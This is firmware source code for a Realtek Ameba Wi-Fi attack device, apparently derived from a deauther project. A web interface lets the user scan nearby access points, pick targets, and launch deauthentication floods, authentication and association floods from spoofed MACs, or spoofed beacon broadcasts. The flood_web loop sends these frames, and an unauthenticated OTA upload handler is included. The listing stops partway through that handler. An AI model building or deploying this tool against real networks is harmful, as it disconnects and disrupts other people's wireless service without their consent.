#include "LOGUARTClass.h"
#include "vector"
#include "wifi_conf.h"
#include "map"
#include "wifi_cust_tx.h"
#include "wifi_util.h"
#include "wifi_structures.h"
#include "debug.h"
#include "WiFi.h"
#include "WiFiServer.h"
#include "WiFiClient.h"
#include <AmebaMDNS.h>
#include "Button.h"
#include "OTA_Update.h"

volatile bool web_only = false;

uint8_t beacon_bssid[6];

typedef struct {
  String ssid;
  String bssid_str;
  uint8_t bssid[6];
  short rssi;
  uint8_t channel;
} WiFiScanResult;

volatile bool display_working = false;
volatile bool wifi_working = false;

char *ssid = WIFI_SSID;
char *pass = WIFI_PASS;

int current_channel = 1;
std::vector<WiFiScanResult> scan_results;
std::map<int, std::vector<int>> deauth_channels;
std::vector<int> chs_idx;
uint32_t current_ch_idx = 0;
uint32_t sent_frames = 0;

WiFiServer server(80);
uint8_t deauth_bssid[6];
uint16_t deauth_reason = 2;

int frames_per_deauth = 5;
int send_delay = 5;
bool isDeauthing = false;
bool led = true;

// Station-mode auto-reconnect state. A scan or an attack hops the single
// radio off your WiFi channel and drops the station; there is no hardware
// auto-rejoin, so we poll the link and call WiFi.begin() again when it is
// down (and we are not mid-attack). sta_mode is set once we join at boot.
bool sta_mode = false;
unsigned long last_sta_check = 0;
const unsigned long STA_CHECK_INTERVAL = 5000;  // ms between rejoin attempts

rtw_result_t scanResultHandler(rtw_scan_handler_result_t *scan_result) {
  rtw_scan_result_t *record;
  if (scan_result->scan_complete == 0) {
    record = &scan_result->ap_details;
    record->SSID.val[record->SSID.len] = 0;
    WiFiScanResult result;
    result.ssid = String((const char *)record->SSID.val);
    result.channel = record->channel;
    result.rssi = record->signal_strength;
    memcpy(&result.bssid, &record->BSSID, 6);
    char bssid_str[] = "XX:XX:XX:XX:XX:XX";
    snprintf(bssid_str, sizeof(bssid_str), "%02X:%02X:%02X:%02X:%02X:%02X", result.bssid[0], result.bssid[1], result.bssid[2], result.bssid[3], result.bssid[4], result.bssid[5]);
    result.bssid_str = bssid_str;
    scan_results.push_back(result);
  }
  return RTW_SUCCESS;
}

int scanNetworks() {
  DEBUG_SER_PRINT("Scanning WiFi networks (5s)...");
  scan_results.clear();
  if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
    delay(5000);
    DEBUG_SER_PRINT(" done!\n");
    return 0;
  } else {
    DEBUG_SER_PRINT(" failed!\n");
    return 1;
  }
}

String parseRequest(String request) {
  int path_start = request.indexOf(' ');
  if (path_start < 0) return "/";
  path_start += 1;
  int path_end = request.indexOf(' ', path_start);
  if (path_end < 0) return "/";
  return request.substring(path_start, path_end);
}

std::vector<std::pair<String, String>> parsePost(String &request) {
    std::vector<std::pair<String, String>> post_params;

    // Find the start of the body
    int body_start = request.indexOf("\r\n\r\n");
    if (body_start == -1) {
        return post_params; // Return an empty vector if no body found
    }
    body_start += 4;

    // Extract the POST data
    String post_data = request.substring(body_start);

    int start = 0;
    int end = post_data.indexOf('&', start);

    // Loop through the key-value pairs
    while (end != -1) {
        String key_value_pair = post_data.substring(start, end);
        int delimiter_position = key_value_pair.indexOf('=');

        if (delimiter_position != -1) {
            String key = key_value_pair.substring(0, delimiter_position);
            String value = key_value_pair.substring(delimiter_position + 1);
            post_params.push_back({key, value}); // Add the key-value pair to the vector
        }

        start = end + 1;
        end = post_data.indexOf('&', start);
    }

    // Handle the last key-value pair
    String key_value_pair = post_data.substring(start);
    int delimiter_position = key_value_pair.indexOf('=');
    if (delimiter_position != -1) {
        String key = key_value_pair.substring(0, delimiter_position);
        String value = key_value_pair.substring(delimiter_position + 1);
        post_params.push_back({key, value});
    }

    return post_params;
}

String makeResponse(int code, String content_type) {
  String response = "HTTP/1.1 " + String(code) + " OK\n";
  response += "Content-Type: " + content_type + "\n";
  response += "Connection: close\n\n";
  return response;
}

String makeRedirect(String url) {
  String response = "HTTP/1.1 302 Found\r\n";
  response += "Location: " + url + "\r\n";
  response += "Connection: close\r\n";
  response += "Content-Length: 0\r\n";
  response += "\r\n";
  return response;
}

void handleRoot(WiFiClient &client) {
  String response = makeResponse(200, "text/html") + R"(
  <!DOCTYPE html>
  <html lang="en">
  <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="theme-color" content="#36393E">
    <title>)" + String(BW_TITLE_STR) + R"( - WebUI</title>
    <style>
    /* Base on Spacehuhn css file. Copyright (c) 2020 Spacehuhn Technologies: https://github.com/spacehuhntech/esp8266_deauther */
      body {
        background: #36393e;
        color: #bfbfbf;
        font-family: sans-serif;
      }

      h3{
        background: #2f3136;
        color: #bfbfbb;
        padding: .2em 1em;
        border-radius: 3px;
        font-weight: 100;
        text-align: center;
        width: 50%;
      }

      .centered{
        display: flex;
        justify-content: center;
      }
      h1 {
        font-size: 1.7rem;
        margin-top: 1rem;
        background: #2f3136;
        color: #bfbfbb;
        padding: .2em 1em;
        border-radius: 3px;
        border-left: solid #20c20e 5px;
        border-right: solid #20c20e 5px;
        font-weight: 100;
        text-align: center;
      }

      h2 {
        font-size: 1.1rem;
        margin-top: 1rem;
        background: #2f3136;
        color: #bfbfbb;
        padding: .4em 1em;
        border-radius: 3px;
        border-left: solid #20c20e 5px;
        font-weight: 100;
      }

      table {
        border-collapse: collapse;
        width: 100%;
        min-width: auto;
        margin-bottom: 2em;
      }

      td {
        word-break: keep-all;
        text-align: left;
        border-bottom: 1px solid #5d5d5d;
      }
      
      .tdMeter {
        word-break: break-all;
        padding-right: 10px;
        text-align: left;
        border-bottom: 1px solid #5d5d5d;
      }

      .tdFixed{
        word-break: keep-all;
        padding: 10px 6px;
        text-align: center;
        border-bottom: 1px solid #5d5d5d;
      }

      th {
          word-break: break-word;
          text-align: left;
          border-bottom: 1px solid #5d5d5d;
      }

      p {
        margin: .5em 0;
      }
      .bold {
        font-weight: bold;
      }

      .right {
        display: flex;
        flex-direction: row-reverse;
      }

      .container {
        display: flex;
        flex-direction: column;
        width: 100%;
      }

      .checkBoxContainer {
        display: block;
        position: relative;
        padding-left: 25px;
        margin-bottom: 12px;
        cursor: pointer;
        font-size: 22px;
        user-select: none;
        height: 32px;
      }

      .checkBoxContainer input {
        position: absolute;
        opacity: 0;
        cursor: pointer;
      }

      .checkmark {
        position: absolute;
        top: 8px;
        left: 0;
        height: 28px;
        width: 28px;
        background-color: #2F3136;
        border-radius: 4px;
      }

      .checkmark:after {
        content: "";
        position: absolute;
        display: none;
      }

      .checkBoxContainer input:checked ~ .checkmark:after {
        display: block;
      }

      .checkBoxContainer .checkmark:after {
        left: 10px;
        top: 7px;
        width: 4px;
        height: 10px;
        border: solid white;
        border-width: 0 3px 3px 0;
        transform: rotate(45deg);
      }
              /* Meter */
      .meter_background{
        background: #42464D;
        word-break: normal;
      }
      .meter_forground{
        color: #fff;
        padding: 4px 0;
      }
      .meter_green{
        background: #43B581;
      }
      .meter_orange{
        background: #FAA61A;
      }
      .meter_red{
        background: #F04747;
      }
      .meter_value{
        padding-left: 8px;
      }

      @keyframes fadeIn {
        0% {
            opacity: 0;
        }
        100% {
            opacity: 1;
        }
      }

      hr {
        background: #3e4146;
      }
      
      .button-container {
        display: flex;
        justify-content: start;
        align-items: center;
        align-content: center;
        column-gap: 15px;
      }

      .button-double{
        display: flex;
        flex-direction: column;
        justify-content: start;
        align-items: center;
        align-content: center;
        row-gap: 15px;
      }

      .attack-buttons {
        display: flex;
        gap: 15px;
        flex-direction: column;
        align-items: flex-end;
      }

      .attack-row {
        display: flex;
        gap: 15px;
        padding: 3px 0;
      }

      .upload-script,
      .button,
      button,
      input[type=submit],
      input[type=reset],
      input[type=button] {
        display: inline-block;
        height: 38px;
        color: #fff;
        text-align: center;
        font-size: 11px;
        font-weight: 600;
        line-height: 38px;
        letter-spacing: .1rem;
        text-transform: uppercase;
        text-decoration: none;
        white-space: nowrap;
        background: #2f3136;
        border-radius: 4px;
        border: 0;
        cursor: pointer;
        box-sizing: border-box;
        padding: 0 20px;
      }

      button:hover,
      input[type=submit]:hover,
      input[type=reset]:hover,
      input[type=button]:hover {
        background: #42444a;
      }

      button:active,
      input[type=submit]:active,
      input[type=reset]:active,
      input[type=button]:active {
        transform: scale(.93);
      }

      button:disabled:hover,
      input[type=submit]:disabled:hover,
      input[type=reset]:disabled:hover,
      input[type=button]:disabled:hover {
        background: white;
        cursor: not-allowed;
        opacity: .40;
        filter: alpha(opacity=40);
        transform: scale(1);
      }

      button::-moz-focus-inner {
        border: 0;
      }

      input[type=email],
      input[type=number],
      input[type=search],
      input[type=text],
      input[type=tel],
      input[type=url],
      input[type=password],
      textarea,
      select {
        text-align: center;
        height: 38px;
        padding: 0 5px;
      }

      .shortInput{
        width: 28px;
      }

      .longInput{
        width: 138px;
      }
      
      input.attack-stop {
        max-width: 100%;
        color: #f00;
        border: 2px solid #f00;
        padding: 0 20px;
        margin-top: 6px;
        font-weight: 600;
        display: block;
        width: calc(100vw - 35px);
      }
      /* --- usability additions --- */
      * { box-sizing: border-box; }
      .toolbar {
        display: flex;
        gap: 10px;
        justify-content: flex-end;
        margin: .4em 0;
      }
      .linkbtn {
        height: 30px;
        line-height: 30px;
        font-size: 10px;
        padding: 0 12px;
        background: #2f3136;
        color: #bfbfbf;
        border: 0;
        border-radius: 4px;
        cursor: pointer;
        text-transform: uppercase;
        letter-spacing: .08rem;
      }
      .linkbtn:hover { background: #42444a; }
      .table-wrap { width: 100%; overflow-x: auto; }
      .empty {
        text-align: center;
        color: #9aa0a6;
        padding: 16px 8px;
        font-style: italic;
      }
      .hint {
        color: #9aa0a6;
        font-size: .82rem;
        margin: .3em 0 1em;
        max-width: 60ch;
      }
      .run-banner {
        position: sticky;
        top: 0;
        z-index: 5;
        display: none;
        align-items: center;
        gap: 10px;
        background: #2f3136;
        border-left: solid #20c20e 5px;
        border-radius: 3px;
        padding: .5em 1em;
        margin: .6em 0;
      }
      .dot {
        width: 10px;
        height: 10px;
        border-radius: 50%;
        background: #43B581;
        animation: pulse 1.2s infinite;
      }
      @keyframes pulse {
        0% { opacity: .35; }
        50% { opacity: 1; }
        100% { opacity: .35; }
      }
      .field { align-items: flex-start; }
      .field label {
        font-size: .72rem;
        letter-spacing: .06rem;
        text-transform: uppercase;
        color: #9aa0a6;
      }
      :focus-visible {
        outline: 2px solid #20c20e;
        outline-offset: 2px;
      }
      @media (max-width: 480px) {
        h3 { width: auto; }
        .attack-row { flex-wrap: wrap; }
      }
      @media (prefers-reduced-motion: reduce) {
        .dot { animation: none; }
        button:active,
        input[type=submit]:active { transform: none; }
      }
      .danger {
        background: #3a2326;
        border-left: solid #F04747 5px;
        border-radius: 3px;
        padding: .6em 1em;
        margin: .6em 0;
        color: #f0b3b3;
        font-size: .85rem;
        max-width: 60ch;
      }
      .danger code { color: #fff; }
      #fwProgress { width: 100%; height: 18px; margin: .4em 0; }
    </style>
  </head>
  <body>
  <div class="container">
    <h1 class="bold">)" + String(BW_TITLE_STR) + R"(</h1>
      <div class="right">
        <div class="button-container">
          <form id="rescanForm" method="post" action="/rescan">
              <input type="submit" value="Rescan Network">
          </form>
        </div>
      </div>
      <div id="runbanner" class="run-banner" role="status">
        <span class="dot" aria-hidden="true"></span>
        <span><strong>Attack running</strong> &mdash; <span id="run-mode">-</span></span>
      </div>

      <form id="attackForm" method="post" action="/perform_attack">
      <h2>Access Points: )" + String(scan_results.size()) + R"(</h2>
      <div class="centered">
        <h3 class="bold">5 GHz networks</h3>
      </div>
      <div class="toolbar">
        <button type="button" class="linkbtn" data-band="tbl5" data-act="all">Select all</button>
        <button type="button" class="linkbtn" data-band="tbl5" data-act="none">Clear</button>
      </div>
      <div class="table-wrap">
        <table id="tbl5">
          <tr>
            <th>SSID</th>
            <th class='tdFixed'>CH</th>
            <th>BSSID</th>
            <th>Signal</th>
            <th class='selectColumn'>Pick</th>
          </tr>
  )" +
  // Insert 5 GHz network list
  (
    [&]() -> String {
      String html = "";
      for (uint32_t i = 0; i < scan_results.size(); i++) {
        if (scan_results[i].channel >= 36) {
          String color = "";
          int width = scan_results[i].rssi + 120;
          int colorWidth = scan_results[i].rssi + 130;

          if (colorWidth < 50) color = "meter_red";
          else if (colorWidth < 70) color = "meter_orange";
          else color = "meter_green";

          html += "<tr>";
          html += "<td>" + String((scan_results[i].ssid.length() > 0) ? scan_results[i].ssid : "**HIDDEN**") + "</td>";
          html += "<td class='tdFixed'>" + String(scan_results[i].channel) + "</td>";
          html += "<td>" + scan_results[i].bssid_str + "</td>";
          html += "<td class='tdMeter'><div class='meter_background'> <div class='meter_forground " + String(color) + "' style='width: " + String(width) + "%'><div class='meter_value'>" + String(scan_results[i].rssi) + "</div></div></div></td>";
          html += "<td><label class='checkBoxContainer'><input type='checkbox' class='netbox' name='network' value='" + String(i) + "' aria-label='Select " + scan_results[i].bssid_str + "'><span class='checkmark'></span></label></td>";
          html += "</tr>";
        }
      }
      if (html.length() == 0) html = "<tr><td colspan='5' class='empty'>No networks in this band. Tap Rescan.</td></tr>";
      return html;
    })()
  + R"(
        </table>
        </div>
        <div class="centered">
          <h3 class="bold">2.4 GHz networks</h3>
        </div>
        <div class="toolbar">
          <button type="button" class="linkbtn" data-band="tbl24" data-act="all">Select all</button>
          <button type="button" class="linkbtn" data-band="tbl24" data-act="none">Clear</button>
        </div>
        <div class="table-wrap">
          <table id="tbl24">
            <tr>
              <th>SSID</th>
              <th class='tdFixed'>CH</th>
              <th>BSSID</th>
              <th>Signal</th>
              <th class='selectColumn'>Pick</th>
            </tr>
  )" +
  // Insert 2.4 GHz network list
  (
    [&]() -> String {
      String html = "";
      for (uint32_t i = 0; i < scan_results.size(); i++) {
        if (scan_results[i].channel <= 14) {
          String color = "";
          int width = scan_results[i].rssi + 120;
          int colorWidth = scan_results[i].rssi + 130;

          if (colorWidth < 50) color = "meter_red";
          else if (colorWidth < 70) color = "meter_orange";
          else color = "meter_green";
          
          html += "<tr>";
          html += "<td>" + String((scan_results[i].ssid.length() > 0) ? scan_results[i].ssid : "**HIDDEN**") + "</td>";
          html += "<td class='tdFixed'>" + String(scan_results[i].channel) + "</td>";
          html += "<td>" + scan_results[i].bssid_str + "</td>";
          html += "<td class='tdMeter'><div class='meter_background'> <div class='meter_forground " + String(color) + "' style='width: " + String(width) + "%'><div class='meter_value'>" + String(scan_results[i].rssi) + "</div></div></div></td>";
          html += "<td><label class='checkBoxContainer'><input type='checkbox' class='netbox' name='network' value='" + String(i) + "' aria-label='Select " + scan_results[i].bssid_str + "'><span class='checkmark'></span></label></td>";
          html += "</tr>";
        }
      }
      if (html.length() == 0) html = "<tr><td colspan='5' class='empty'>No networks in this band. Tap Rescan.</td></tr>";
      return html;
    })()
  + R"(
        </table>
        </div>
        <p class="hint">Pick targets above, then choose an action. Deauth kicks clients off the selected APs. Authentication and Association flood the AP with fake clients (best on 2.4 GHz). Beacon broadcasts spoofed networks.</p>
        <div class="right">
          <div class="attack-buttons">
            <div class="attack-row">
              <input type="submit" value="Deauth" name="action_type">
            </div>
            <div class="attack-row">
              <input type="submit" value="Authentication" name="action_type">
              <input type="submit" value="Association" name="action_type">
              <input type="submit" value="Beacon" name="action_type">
            </div>
          </div>
        </div>
      </form>
      <div id="stopwrap" class="right")" + String(!isDeauthing ? " style=\"display: none\"" : "") + R"(>
        <form class="ajax" method="post" action="/stop">
          <div class="button-container">
            <input type="submit" value="Stop attack" class="attack-stop">
          </div>
        </form>
      </div>

      <h2>Dashboard</h2>
    <div class="table-wrap">
    <table aria-live="polite">
      <tr><th>State</th><th>Current value</th></tr>
  )" +
  "<tr><td>Status</td><td id=\"d-status\">" + String(isDeauthing ? "Running" : "Stopped") + "</td></tr>" +
  "<tr><td>LED enabled</td><td id=\"d-led\">" + String(led ? "Yes" : "No") + "</td></tr>" +
  "<tr><td>Frames sent</td><td id=\"d-frames\">" + String(sent_frames) + "</td></tr>" +
  "<tr><td>Send delay (ms)</td><td id=\"d-delay\">" + String(send_delay) + "</td></tr>" +
  "<tr><td>Frames each pass</td><td id=\"d-per\">" + String(frames_per_deauth) + "</td></tr>" +
  "<tr><td>Access points</td><td id=\"d-aps\">" + String(scan_results.size()) + "</td></tr>" +
  R"(
    </table>
    </div>
    <h2>Setup</h2>
      <div class="right">
        <div class="button-double">
          <form class="ajax" method="post" action="/setframes">
            <div class="button-container field">
              <label for="frames">Frames each pass</label>
              <input id="frames" class="longInput" type="number" min="1" max="1000" name="frames" placeholder="e.g. 5">
              <input type="submit" value="Set frames">
            </div>
          </form>

          <form class="ajax" method="post" action="/setdelay">
            <div class="button-container field">
              <label for="delay">Send delay (ms)</label>
              <input id="delay" class="longInput" type="number" min="0" max="5000" name="delay" placeholder="e.g. 5">
              <input type="submit" value="Set delay">
            </div>
          </form>
        </div>
      </div>
    <h2>LED Options</h2>
      <div class="right">
        <div class="button-container">
          <form class="ajax" method="post" action="/led_enable">
              <input class="green" type="submit" value="Turn on LED">
          </form>

          <form class="ajax" method="post" action="/led_disable">
              <input class="red" type="submit" value="Turn off LED">
          </form>
        </div>
      </div>
    <h2>Firmware Update (OTA)</h2>
      <div class="danger">
        <strong>Warning:</strong> upload only a <code>km0_km4_image2.bin</code> built from this firmware. A wrong file or a build without OTA support will need a USB re-flash to recover. The device reboots and drops offline for about 10 seconds. A failed or interrupted upload is safe &mdash; the current firmware keeps running.
      </div>
      <div class="button-container field">
        <label for="fwFile">Firmware image (.bin)</label>
        <input id="fwFile" type="file" accept=".bin">
        <button type="button" id="fwFlash">Flash firmware</button>
      </div>
      <progress id="fwProgress" value="0" max="100" style="display:none"></progress>
      <p id="fwStatus" role="status" class="hint"></p>
  </div>
  <script>
  (function(){
    function el(id){ return document.getElementById(id); }
    function setText(id,v){ var e=el(id); if(e){ e.textContent=v; } }
    function otaSum(bytes){var s=0;for(var i=0;i<bytes.length;i++){s=(s+bytes[i])>>>0;}return s;}
    function flashFirmware(){
      var f = el('fwFile'), status = el('fwStatus'), prog = el('fwProgress'), btn = el('fwFlash');
      if(!f || !f.files || !f.files.length){ status.textContent = 'Choose a .bin file first.'; return; }
      var reader = new FileReader();
      reader.onload = function(){
        var bytes = new Uint8Array(reader.result);
        var len = bytes.length, sum = otaSum(bytes);
        var xhr = new XMLHttpRequest();
        xhr.open('POST', '/ota?len=' + len + '&sum=' + sum);
        xhr.setRequestHeader('Content-Type', 'application/octet-stream');
        btn.disabled = true; prog.style.display = 'block'; prog.value = 0;
        status.textContent = 'Uploading ' + len + ' bytes...';
        xhr.upload.onprogress = function(e){ if(e.lengthComputable){ prog.value = Math.round(e.loaded * 100 / e.total); } };
        xhr.onload = function(){
          if(xhr.status === 200){ prog.value = 100; status.textContent = 'Update written. Device is rebooting - reconnect in about 10 seconds.'; }
          else { btn.disabled = false; status.textContent = 'Update failed: ' + (xhr.responseText || ('HTTP ' + xhr.status)); }
        };
        xhr.onerror = function(){ btn.disabled = false; status.textContent = 'Connection lost. If the upload had finished the device is rebooting (reconnect in ~10 s); otherwise retry.'; };
        xhr.send(bytes);
      };
      reader.onerror = function(){ status.textContent = 'Could not read the file.'; };
      reader.readAsArrayBuffer(f.files[0]);
    }
    function modeName(m){ return ({1:'Deauth',2:'Beacon',3:'Authentication',4:'Association'})[m] || '-'; }
    function render(s){
      setText('d-status', s.running ? ('Running (' + modeName(s.mode) + ')') : 'Stopped');
      setText('d-led', s.led ? 'Yes' : 'No');
      setText('d-frames', (s.frames || 0).toLocaleString());
      setText('d-delay', s.delay);
      setText('d-per', s.per);
      setText('d-aps', s.aps);
      setText('run-mode', modeName(s.mode));
      var b = el('runbanner'); if(b){ b.style.display = s.running ? 'flex' : 'none'; }
      var st = el('stopwrap'); if(st){ st.style.display = s.running ? 'block' : 'none'; }
    }
    function poll(){
      fetch('/status', {cache:'no-store'})
        .then(function(r){ return r.json(); })
        .then(render)
        .catch(function(){});
    }
    function ajax(form, extra){
      var data = new URLSearchParams(new FormData(form));
      if(extra){ for(var k in extra){ data.set(k, extra[k]); } }
      return fetch(form.getAttribute('action'), {method:'POST', body:data, redirect:'manual'})
        .then(poll).catch(function(){});
    }
    document.addEventListener('DOMContentLoaded', function(){
      poll();
      setInterval(poll, 1500);
      var lastAction = 'Deauth';
      document.querySelectorAll('[name=action_type]').forEach(function(btn){
        btn.addEventListener('click', function(){ lastAction = btn.value; });
      });
      var af = el('attackForm');
      if(af){
        af.addEventListener('submit', function(e){
          e.preventDefault();
          if(!af.querySelector('.netbox:checked')){
            alert('Select at least one network first.');
            return;
          }
          ajax(af, {action_type:lastAction});
        });
      }
      document.querySelectorAll('form.ajax').forEach(function(f){
        f.addEventListener('submit', function(e){ e.preventDefault(); ajax(f); });
      });
      document.querySelectorAll('[data-band]').forEach(function(btn){
        btn.addEventListener('click', function(){
          var tbl = el(btn.getAttribute('data-band'));
          if(!tbl){ return; }
          var on = btn.getAttribute('data-act') === 'all';
          tbl.querySelectorAll('.netbox').forEach(function(b){ b.checked = on; });
        });
      });
      var rs = el('rescanForm');
      if(rs){
        rs.addEventListener('submit', function(){
          var b = rs.querySelector('input[type=submit]');
          if(b){ b.value = 'Scanning...'; b.disabled = true; }
        });
      }
      var fw = el('fwFlash');
      if(fw){ fw.addEventListener('click', flashFirmware); }
    });
  })();
  </script>
  </body>
  </html>
  )";

  client.write(response.c_str());
}
void handle404(WiFiClient &client) {
  String response = makeResponse(404, "text/plain");
  response += "Not found!";
  client.write(response.c_str());
}

void web_setup() {
  pinMode(LED_R, OUTPUT);
  pinMode(LED_G, OUTPUT);
  pinMode(LED_B, OUTPUT);
  DEBUG_SER_INIT();

  // Station mode is enabled only when STA_SSID is set (see Secrets.h).
  bool sta_connected = false;
  if (strlen(STA_SSID) > 0) {
    Serial.print("Joining WiFi: ");
    Serial.println(STA_SSID);
    int tries = 0;
    int wifi_status = WiFi.begin((char *)STA_SSID, STA_PASS);
    while (wifi_status != WL_CONNECTED && ++tries < 3) {
      delay(1000);
      wifi_status = WiFi.begin((char *)STA_SSID, STA_PASS);
    }
    sta_connected = (wifi_status == WL_CONNECTED);
  }

  if (sta_connected) {
    sta_mode = true;   // enable the auto-reconnect watchdog (sta_maintain)
    uint8_t mac[6];
    WiFi.macAddress(mac);
    char macbuf[18];
    snprintf(macbuf, sizeof(macbuf), "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    Serial.print("STA connected   IP: ");
    Serial.print(WiFi.localIP());
    Serial.print("   MAC: ");
    Serial.println(macbuf);
    Serial.print("Reserve this MAC on your router for a static IP. mDNS: ");
    Serial.print(STA_HOSTNAME);
    Serial.println(".local");
    // Advertise an HTTP service over mDNS (best-effort discovery).
    MDNS.begin();
    MDNSService *mdns_http = new MDNSService((char *)STA_HOSTNAME,
                                             (char *)"_http._tcp",
                                             (char *)"local", 80);
    MDNS.registerService(*mdns_http);
  } else {
    if (strlen(STA_SSID) > 0) {
      Serial.println("STA connect failed - falling back to AP mode");
    }
    WiFi.apbegin(ssid, pass, (char *)String(current_channel).c_str());
  }

  // In station mode, skip the boot-time scan. On this single-radio chip a
  // full scan drags the antenna across all channels for 5s (see
  // scanNetworks()), which pulls the station off your home channel right
  // after it connects and leaves it unreachable (no ping, no WebUI). The
  // target list is populated on demand instead (WebUI /rescan, or the
  // display's Scan menu) when you actually need it. AP mode keeps the
  // original behavior.
  if (!sta_connected) {
    scanNetworks();
  }

#ifdef DEBUG
  for (uint i = 0; i < scan_results.size(); i++) {
    DEBUG_SER_PRINT(scan_results[i].ssid + " ");
    for (int j = 0; j < 6; j++) {
      if (j > 0) DEBUG_SER_PRINT(":");
      DEBUG_SER_PRINT(scan_results[i].bssid[j], HEX);
    }
    DEBUG_SER_PRINT(" " + String(scan_results[i].channel) + " ");
    DEBUG_SER_PRINT(String(scan_results[i].rssi) + "\n");
  }
#endif

  server.begin();

  if (led) {
    digitalWrite(LED_R, HIGH);
  }
}
#define DEAUTH 1
#define BEACON 2
#define AUTH 3
#define ASSOC 4

void random_mac(uint8_t *mac) {
  for (int i = 0; i < 6; i++) mac[i] = random(0x00, 0xFF);
  mac[0] = (mac[0] & 0xFE) | 0x02;
}
void flood_web(int mode){
  if (isDeauthing && !deauth_channels.empty()) {
    for (auto& group : deauth_channels) {

      int ch = group.first;
      if (ch == chs_idx[current_ch_idx]) {
        wext_set_channel(WLAN0_NAME, ch);
        std::vector<int>& networks = group.second;

        for (int i = 0; i < frames_per_deauth; i++) {
          uint8_t random_src[6];
          random_mac(random_src);
          uint16_t seq = i & 0xFFF;
          if (led) {
            digitalWrite(LED_B, HIGH);
          }
          for (int idx : networks) {
            memcpy(deauth_bssid, scan_results[idx].bssid, 6);
            String ssid = scan_results[idx].ssid;
            String ssid_for_B = ssid;
            ssid_for_B += " ";
            switch(mode){
              case DEAUTH:
                wifi_tx_deauth_frame(deauth_bssid,(void *) "\xFF\xFF\xFF\xFF\xFF\xFF",deauth_reason);
                break;
              case BEACON:
                wifi_tx_beacon_frame_Privacy_RSN_IE(deauth_bssid, (void *) "\xFF\xFF\xFF\xFF\xFF\xFF",ssid_for_B.c_str());
                break;
              case AUTH:
                wifi_tx_auth_frame(random_src, (void*)deauth_bssid, seq);
                break;
              case ASSOC:
                wifi_tx_assoc_frame(random_src, (void*)deauth_bssid, ssid.c_str(), seq);
                break;
            }
            sent_frames++;
          }
          delay(send_delay);
          if (led) {
            digitalWrite(LED_B, LOW);
          }
        }
      }
    }
    current_ch_idx++;
    if (current_ch_idx >= chs_idx.size()) {
      current_ch_idx=0;
    }
    // Return to the home channel only after an actual attack hop cycle.
    // Doing this unconditionally (as before) forced the radio to
    // current_channel (=1) on every loop, which permanently broke a
    // station-mode link whenever your router was on another channel.
    wext_set_channel(WLAN0_NAME, current_channel);
  }
}
int selectedNum = 0;

void web_attack(int state, String request, String path){
  Serial.println(state);
  std::vector<std::pair<String, String>> post_data = parsePost(request);
  deauth_channels.clear();
  chs_idx.clear();
  for (auto& param : post_data) {
    if (param.first == "network") {
      int idx = String(param.second).toInt();
      int ch = scan_results[idx].channel;
      Serial.println(ch);
      Serial.println(idx);
      deauth_channels[ch].push_back(idx);
      chs_idx.push_back(ch);
    } else if (param.first == "reason") {
      deauth_reason = String(param.second).toInt();
    }
  }
  if (!deauth_channels.empty()) {
    isDeauthing = true;
    selectedNum = state;
  }
}

// Keep the station link alive. Called every loop; cheap until the 5s timer
// elapses. Never touches the radio during an attack (the attack owns it).
void sta_maintain(){
  if (!sta_mode) return;            // only in station mode
  if (isDeauthing) return;          // don't fight an active attack for the radio
  if (millis() - last_sta_check < STA_CHECK_INTERVAL) return;
  last_sta_check = millis();
  if (WiFi.status() == WL_CONNECTED) return;   // link is healthy
  Serial.println("STA link down - rejoining WiFi...");
  if (WiFi.begin((char *)STA_SSID, STA_PASS) == WL_CONNECTED) {
    Serial.print("STA reconnected   IP: ");
    Serial.println(WiFi.localIP());
  } else {
    Serial.println("STA rejoin failed; will retry");
  }
}

// Lightweight JSON snapshot polled by the WebUI so the dashboard updates live
// (frame counter, status, LED) without reloading the whole page.
void handleStatus(WiFiClient &client) {
  String json = "{";
  json += "\"running\":"; json += (isDeauthing ? "true" : "false");
  json += ",\"led\":";    json += (led ? "true" : "false");
  json += ",\"frames\":" + String(sent_frames);
  json += ",\"delay\":"  + String(send_delay);
  json += ",\"per\":"    + String(frames_per_deauth);
  json += ",\"mode\":"   + String(isDeauthing ? selectedNum : 0);
  json += ",\"aps\":"    + String(scan_results.size());
  json += "}";
  String response = makeResponse(200, "application/json") + json;
  client.write(response.c_str());
}

// ---- OTA upload (POST /ota) ------------------------------------------------
// Parse "Name:" value from the raw header block as a long, or -1 if absent.
long otaHeaderLong(const String &headers, const char *name) {
  String key = String(name) + ":";
  int at = headers.indexOf(key);
  if (at < 0) return -1;
  at += key.length();
  while (at < (int)headers.length() && headers[at] == ' ') at++;
  return strtol(headers.c_str() + at, NULL, 10);
}

// Parse "key=" from a path's query string as an unsigned 32-bit value, or 0.
uint32_t otaQueryU32(const String &path, const char *key) {
  String k = String(key) + "=";
  int at = path.indexOf(k);
  if (at < 0) return 0;
  at += k.length();
  return (uint32_t)strtoul(path.c_str() + at, NULL, 10);
}

static void otaFail(WiFiClient &client, int code, const char *msg) {
  ota_abort();
  client.write(makeResponse(code, "text/plain").c_str());
  client.write(msg);
}

// Stream the raw firmware body straight to the inactive flash slot. The body
// is never buffered whole. On success the device reboots into the new image;
// on any failure the running firmware is left untouched.
void handleOTA(WiFiClient &client, String &headers, String &path) {
  // An upload owns the radio: stop any attack so it cannot hop channels.
  isDeauthing = false;
  deauth_channels.clear();
  chs_idx.clear();

  long len = (long)otaQueryU32(path, "len");
  uint32_t sum = otaQueryU32(path, "sum");
  long contentLen = otaHeaderLong(headers, "Content-Length");

  if (len <= 0 || len > (long)OTA_SLOT_SPAN || contentLen != len) {
    client.write(makeResponse(400, "text/plain").c_str());
    client.write("Bad length (len/sum query must match Content-Length)");
    return;
  }
  if (!ota_begin((uint32_t)len)) {
    client.write(makeResponse(500, "text/plain").c_str());
    client.write("Cannot start OTA: no valid inactive slot");
    return;
  }

  uint8_t buf[512];
  long received = 0;
  unsigned long last = millis();
  while (received < len) {
    if (client.available() <= 0) {
      if (millis() - last > 15000) { otaFail(client, 500, "Upload timed out"); return; }
      delay(1);
      continue;
    }
    long remaining = len - received;
    int want = (remaining < (long)sizeof(buf)) ? (int)remaining : (int)sizeof(buf);
    int got = client.read(buf, want);
    if (got <= 0) {
      if (millis() - last > 15000) { otaFail(client, 500, "Upload stalled"); return; }
      delay(1);
      continue;
    }
    if (!ota_write(buf, (uint32_t)got)) { otaFail(client, 500, "Flash write failed"); return; }
    received += got;
    last = millis();
  }

